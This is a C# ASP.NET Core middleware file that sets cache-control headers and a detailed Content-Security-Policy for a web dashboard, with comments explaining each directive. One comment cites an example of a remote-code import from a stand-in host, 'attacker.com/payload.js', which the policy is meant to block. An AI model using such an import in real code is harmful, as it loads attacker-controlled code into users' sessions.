using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Http;

namespace Nexus.Service.Security;

// Per-response cache-control and CSP headers for the SPA shell and HTML payloads, and revalidate-always for the pairing and liveness answers.
internal static class SecurityHeadersMiddleware
{
    private static readonly HashSet<string> NoCacheShellPaths =
        new(StringComparer.OrdinalIgnoreCase) { "/", "/index.html", "/sw.js", "/manifest.webmanifest", "/panel-phone.webmanifest" };

    // Always revalidated, never no-store: a no-store answer cannot overwrite an entry an old build left in the Q60 host's OkHttp cache.
    private static readonly HashSet<string> RevalidateApiPaths =
        new(StringComparer.OrdinalIgnoreCase) { "/pair", "/ping", "/ready" };

    // CSP: applied to HTML responses (the panel SPA + any /panel/* shell).
    // Module workers inherit their creator document's CSP, so a policy here
    // also gates `import()` calls inside Tier 2 widget workers - blocking
    // `import("https://attacker.com/payload.js")` while still allowing
    // same-origin sibling imports under /apps-api/code/...
    //
    // 'unsafe-inline' on script-src/style-src is required for the SPA's
    // bootstrap script + React inline styles. It doesn't widen the
    // worker-import attack surface - `import()` resolution checks
    // host-source matches against the URL's origin, not against inline.
    //
    // Image whitelist covers Steam (avatars/game icons/game headers from
    // Valve CDNs) + Discord (avatars/guild icons/banners) + usercontent.
    // hellonexus.com (user-uploaded Nexus account avatars, R2-backed). All
    // are CDN-hosted URLs returned by the upstream APIs with no service-side
    // proxy, so the browser fetches them directly.
    //
    // frame-ancestors 'self' (not 'none') so PanelEmbedFrame.tsx can iframe
    // /panel?simulator=1 for the Y70/panel device popup. Same-origin only.
    //
    // connect-src must list the cloud API origin (api.hellonexus.com): the SPA
    // fetches the benchmark leaderboard + System Builder catalog directly from
    // it (VITE_API_URL in build:service), cross-origin from the service-served
    // http://localhost:9400 shell, so 'self' does not cover it. It also
    // mirrors the img-src CDN hosts, blob:, and the font endpoints: the panel
    // screenshot exporter (PanelEmbedFrame capture) re-reads every rendered
    // image and @font-face binary through fetch() to inline them, so any
    // source img-src/font-src can display must also be connectable or the
    // export degrades. blob: additionally covers three.js's GLTFLoader (the 3D
    // lighting scene, and app Canvas renderer workers, which inherit this
    // policy), which loads a GLB's embedded textures by fetch()ing blob: object
    // URLs (ImageBitmapLoader) - without it the models render untextured.
    private const string ContentSecurityPolicy =
        "default-src 'self'; " +
        // wasm-unsafe-eval: a Canvas renderer's meshopt decoder (compressed GLB)
        // instantiates its WASM module from inline bytes.
        "script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval' blob:; " +
        "worker-src 'self' blob:; " +
        "child-src 'self' blob:; " +
        // frame-src: otherwise child-src governs frames and the SDK YouTube
        // primitive (nexus-web src/sandbox/ui/LayerStage.tsx) is refused.
        // Path-scoped to the embed player.
        // build.hellonexus.com: the Build app iframes the portal; its frame-ancestors must list the dashboard origins.
        "frame-src 'self' blob: https://www.youtube.com/embed/ https://www.youtube-nocookie.com/embed/ https://build.hellonexus.com; " +
        "style-src 'self' 'unsafe-inline'; " +
        "font-src 'self' data:; " +
        "img-src 'self' data: blob: " +
        "https://*.steamstatic.com https://media.steampowered.com " +
        "https://cdn.discordapp.com https://media.discordapp.net " +
        "https://usercontent.hellonexus.com; " +
        "media-src 'self' data: blob:; " +
        "connect-src 'self' ws: wss: blob: https://api.hellonexus.com " +
        "https://*.steamstatic.com https://media.steampowered.com " +
        "https://cdn.discordapp.com https://media.discordapp.net " +
        "https://usercontent.hellonexus.com; " +
        "frame-ancestors 'self'; " +
        "base-uri 'self'; " +
        "object-src 'none'";

#if DEV_TOOLS || INTERNAL_ALPHA
    // The account's Billing tab frames the checkout page the cloud API serves; a build without that tab keeps the policy above as it is.
    internal static readonly string Policy = WithBillingEmbed(ContentSecurityPolicy, Nexus.Service.Cloud.CloudApiEndpoint.BaseUrl);
#else
    internal const string Policy = ContentSecurityPolicy;
#endif

    /// <summary>
    /// The policy with the cloud API's origin added to frame-src, and nothing else changed. A base
    /// that is not an absolute http or https URL adds nothing. The frames that page opens in turn
    /// are governed by its own policy, not this one.
    /// </summary>
    internal static string WithBillingEmbed(string policy, string? cloudApiBase)
    {
        if (!Uri.TryCreate(cloudApiBase, UriKind.Absolute, out var api)
            || (api.Scheme != Uri.UriSchemeHttps && api.Scheme != Uri.UriSchemeHttp))
        {
            return policy;
        }
        var start = policy.IndexOf("frame-src ", StringComparison.Ordinal);
        var end = start < 0 ? -1 : policy.IndexOf(';', start);
        return end < 0 ? policy : policy.Insert(end, " " + api.GetLeftPart(UriPartial.Authority));
    }

    public static IApplicationBuilder UseNexusSecurityHeaders(this IApplicationBuilder app) =>
        app.Use(async (ctx, next) =>
        {
            ctx.Response.OnStarting(() =>
            {
                var path = ctx.Request.Path.Value ?? string.Empty;
                // Panel-background assets are immutable (content-addressed by id);
                // they carry their own long-lived Cache-Control from the route so
                // the WebView caches them after one fetch (the Q60 streams over USB-FFS).
                // Route shape: /panel/devices/<deviceId>/background-media/<assetId>/{file,thumbnail}
                var isCacheableBgAsset = path.Contains("/background-media/", StringComparison.OrdinalIgnoreCase)
                    && (path.EndsWith("/file", StringComparison.OrdinalIgnoreCase)
                        || path.EndsWith("/thumbnail", StringComparison.OrdinalIgnoreCase));
                var noCacheShell = !isCacheableBgAsset
                    && (NoCacheShellPaths.Contains(path)
                        || path.StartsWith("/panel", StringComparison.OrdinalIgnoreCase));

                if (noCacheShell)
                {
                    ctx.Response.Headers.CacheControl = "no-store, no-cache, max-age=0, must-revalidate";
                    ctx.Response.Headers.Pragma = "no-cache";
                    ctx.Response.Headers.Expires = "0";
                }

                if (!noCacheShell && RevalidateApiPaths.Contains(path.Length > 1 ? path.TrimEnd('/') : path))
                {
                    ctx.Response.Headers.CacheControl = "private, no-cache";
                }

                var contentType = ctx.Response.ContentType ?? string.Empty;
                var isHtml = contentType.StartsWith("text/html", StringComparison.OrdinalIgnoreCase);
                if (isHtml || noCacheShell)
                {
                    ctx.Response.Headers["Content-Security-Policy"] = Policy;
                    ctx.Response.Headers["X-Content-Type-Options"] = "nosniff";
                }

                return Task.CompletedTask;
            });
            await next();
        });
}
